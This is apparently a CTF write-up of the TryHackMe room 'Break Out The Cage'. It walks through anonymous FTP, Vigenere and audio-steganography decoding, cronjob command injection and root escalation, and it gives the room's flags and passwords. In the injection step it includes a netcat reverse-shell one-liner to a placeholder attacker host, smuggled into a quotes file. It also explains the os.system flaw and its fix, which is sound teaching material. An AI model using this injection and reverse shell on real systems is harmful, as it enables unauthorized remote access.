---
tags:
  - CTF
  - TryHackMe
  - writeup
  - ftp
  - vigenere
  - base64
  - steganography
  - cronjob
  - command-injection
  - python
  - linux-privesc
difficulty: Easy
platform: TryHackMe
date: 2026-04-03
status: Pwned ✅
flags:
  user: "THM{M37AL_0R_P3N_T35T1NG}"
  root: "THM{8R1NG_D0WN_7H3_C493_L0N9_L1V3_M3}"
---

# Break Out The Cage — TryHackMe

---

## Summary

Nicolas Cage themed box with a multi-stage attack chain. FTP anonymous access yields a `dad_tasks` file encoded with base64 and Vigenere cipher. The Vigenere key is extracted from an audio file found via web enumeration (steganography). Decoding produces Weston's SSH password. As weston, a cronjob runs a Python script (`spread_the_quotes.py`) as user `cage` that passes quotes through `os.system("wall " + quote)`. The `.quotes` file is writable by weston, allowing command injection for a reverse shell as cage. The user flag is in cage's home directory. Root escalation comes from cage's email backup: an email contains a Vigenere-encrypted string with the key hinted as "face," decrypting to the root password `cageisnotalegend`.

---

## Flags

| Question | Answer |
|----------|--------|
| Weston's password | `Mydadisghostrideraintthatcoolnocausehesonfirejokes` |
| User flag | `THM{M37AL_0R_P3N_T35T1NG}` |
| Root flag | `THM{8R1NG_D0WN_7H3_C493_L0N9_L1V3_M3}` |

---

## Enumeration

```bash
echo "<TARGET_IP> cage.thm" | sudo tee -a /etc/hosts
nmap -sC -sV <TARGET_IP>
```

```
21/tcp open  ftp     vsftpd 3.0.3 (Anonymous login allowed)
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu
80/tcp open  http    Apache httpd 2.4.29
```

### FTP -- Anonymous Access

```bash
ftp <TARGET_IP>
# Login: anonymous
ftp> ls
# dad_tasks
ftp> get dad_tasks
```

The `dad_tasks` file contains base64-encoded text. Decoding reveals Vigenere-encrypted content.

### Web Enumeration

```bash
gobuster dir -u http://<TARGET_IP>/ -w /usr/share/wordlists/dirb/common.txt -x php,txt,sh
```

Directories found include `/html`, `/scripts`, `/images`, `/auditions`, and others. The `/auditions` directory contains an audio file (`must_practice_corrupt_file.mp3`) with embedded data.

---

## Step 1 — Extracting Weston's Password

### Audio Steganography

Download the audio file from `/auditions/`. The file contains an audible corruption/noise section hiding encoded data. Extract using steganography tools (sonic-visualiser spectrogram or similar methods) to recover the Vigenere key.

### Decoding dad_tasks

1. Base64 decode the `dad_tasks` file
2. Apply Vigenere decryption with the recovered key

The decoded content reveals a task list and Weston's password:

```
Dads Tasks - The RAGE...THE CAGE... THE MAN... THE LEGEND!!!!
...
In case I forget.... Mydadisghostrideraintthatcoolnocausehesonfirejokes
```

**Weston's Password:** `Mydadisghostrideraintthatcoolnocausehesonfirejokes`

---

## Step 2 — SSH as Weston + Cronjob Command Injection (User Flag)

### SSH Access

```bash
ssh weston@<TARGET_IP>
# Password: Mydadisghostrideraintthatcoolnocausehesonfirejokes
```

### Enumeration as Weston

```bash
id
# uid=1001(weston) gid=1001(weston) groups=1001(weston),1000(cage)

sudo -l
# (root) /usr/bin/bees    ← rabbit hole, just prints a Nicolas Cage "NOT THE BEES" message
```

Random Nicolas Cage quotes appear on the terminal periodically, indicating a cronjob.

### Identifying the Cronjob

```bash
find / -type f -user cage 2>/dev/null
# /opt/.dads_scripts/spread_the_quotes.py
# /opt/.dads_scripts/.files/.quotes
```

The Python script:

```python
#!/usr/bin/env python
import os
import random
lines = open("/opt/.dads_scripts/.files/.quotes").read().splitlines()
quote = random.choice(lines)
os.system("wall " + quote)
```

The script reads a random quote and passes it to `os.system("wall " + quote)`. The `.quotes` file is **writable** by weston (via the `cage` group). Since `os.system()` executes through a shell, injecting a semicolon-separated command into `.quotes` gives RCE as cage.

### Exploiting the Cronjob

```bash
echo "pwn; rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <ATTACKER_IP> 4444 >/tmp/f" > /opt/.dads_scripts/.files/.quotes
```

Start a listener and wait for the cronjob:

```bash
nc -lnvp 4444
```

```
cage@national-treasure:~$ id
uid=1000(cage) gid=1000(cage) groups=1000(cage)
```

> [!tip] **os.system() with Unsanitized Input = Command Injection**
> When a Python script uses `os.system("command " + user_data)`, semicolons or backticks in the data break out of the intended command. This is identical to shell injection in any language. The fix is `subprocess.run()` with a list argument (no shell interpretation).

### User Flag

```bash
cat /home/cage/Super_Duper_Checklist
# THM{M37AL_0R_P3N_T35T1NG}
```

---

## Step 3 — Cage to Root via Vigenere Email (Root Flag)

### Email Backup

```bash
ls /home/cage/email_backup/
# email_1  email_2  email_3
cat /home/cage/email_backup/email_3
```

Email 3 (from cage to weston) contains:

```
The note said: haiinspsyanileph

The guy also seems obsessed with my face lately...
I wouldnt be able to FACE that!!
...Face it... he's just odd.
```

The repeated emphasis on **"FACE"** is the Vigenere key hint.

### Vigenere Decryption

Ciphertext: `haiinspsyanileph`
Key: `face`
Plaintext: `cageisnotalegend`

Use CyberChef or dcode.fr Vigenere decoder.

### Switch to Root

```bash
su root
# Password: cageisnotalegend
```

### Root Flag

```bash
cat /root/root.txt
# THM{8R1NG_D0WN_7H3_C493_L0N9_L1V3_M3}
```

---

## Attack Chain Summary

```
FTP anonymous → dad_tasks → base64 + Vigenere decode
  → Weston's SSH password
  → SSH as weston → cronjob runs spread_the_quotes.py as cage
  → Writable .quotes file → command injection via os.system()
  → Reverse shell as cage → user flag (Super_Duper_Checklist)
  → email_backup/email_3 → Vigenere ciphertext, key "face"
  → Decrypted: cageisnotalegend → su root → root flag
```

---

## Key Concepts

**Cronjob Command Injection via Writable Input Files**

When a cronjob script reads from a file and passes its contents to a shell-executing function (`os.system()`, `system()`, backticks), anyone who can write to that input file effectively controls what the cronjob executes. In this room, the Python script ran as `cage` and used `os.system("wall " + quote)`. By writing `;reverse_shell_command` into the quotes file, the semicolon terminates the `wall` command and executes our payload. This pattern applies to any language where user-controlled data reaches a shell.

**Vigenere Cipher in CTFs**

The Vigenere cipher is a polyalphabetic substitution cipher that uses a keyword to shift each letter by a different amount. It appears twice in this room: once for the initial password and once for the root escalation. In CTFs, the key is almost always hinted somewhere in the narrative. Look for repeated emphasis on specific words (here, "FACE" was repeated and capitalized multiple times). CyberChef, dcode.fr, and rumkin.com all have Vigenere solvers.

**Steganography in Audio Files**

Audio steganography hides data in sound files using techniques like LSB encoding, spectrograms, or appended data. Tools like `sonic-visualiser` (spectrogram view), `steghide`, `binwalk`, or simply `strings` can extract hidden content. In this room, the audio file contained the Vigenere key needed to decode the FTP file.

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| `sudo /usr/bin/bees` | Just broadcasts a "NOT THE BEES" message, no privesc |
| Modifying `spread_the_quotes.py` directly | File owned by cage, weston can only read it |
| Brute-forcing cage's SSH | Unnecessary; cronjob injection gives cage shell |
| Using cage's id_rsa key directly | Key exists but the cronjob path is simpler |

---

## Lessons Learned

1. **Writable input files for cronjobs are as dangerous as writable scripts.** You don't need write access to the script itself. If you can modify a file the script reads and passes to a shell, you have command injection. Always check permissions on data files, not just executables.

2. **Narrative clues hide crypto keys.** In themed CTFs, the storyline is part of the puzzle. Repeated emphasis on words ("FACE" in all caps, multiple times) is a deliberate hint toward a cipher key. Read the flavor text carefully.

3. **FTP anonymous access is always worth checking.** Even when it looks empty, hidden files (dot-prefixed) and encoded content are common. Download everything and inspect it with multiple decoding passes.

4. **`os.system()` in Python is inherently unsafe.** Any data flowing into `os.system()` gets shell-interpreted. The secure alternative is `subprocess.run(["command", "arg"], shell=False)`, which prevents injection entirely.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `ftp` | Anonymous file retrieval (dad_tasks) |
| `gobuster` | Web directory enumeration |
| CyberChef / dcode.fr | Base64 decoding + Vigenere decryption |
| `sonic-visualiser` / audio stego tools | Key extraction from audio file |
| `nc` | Reverse shell listener |
| `pspy` (optional) | Cronjob identification |

---

*TryHackMe — Break Out The Cage | Pwned*
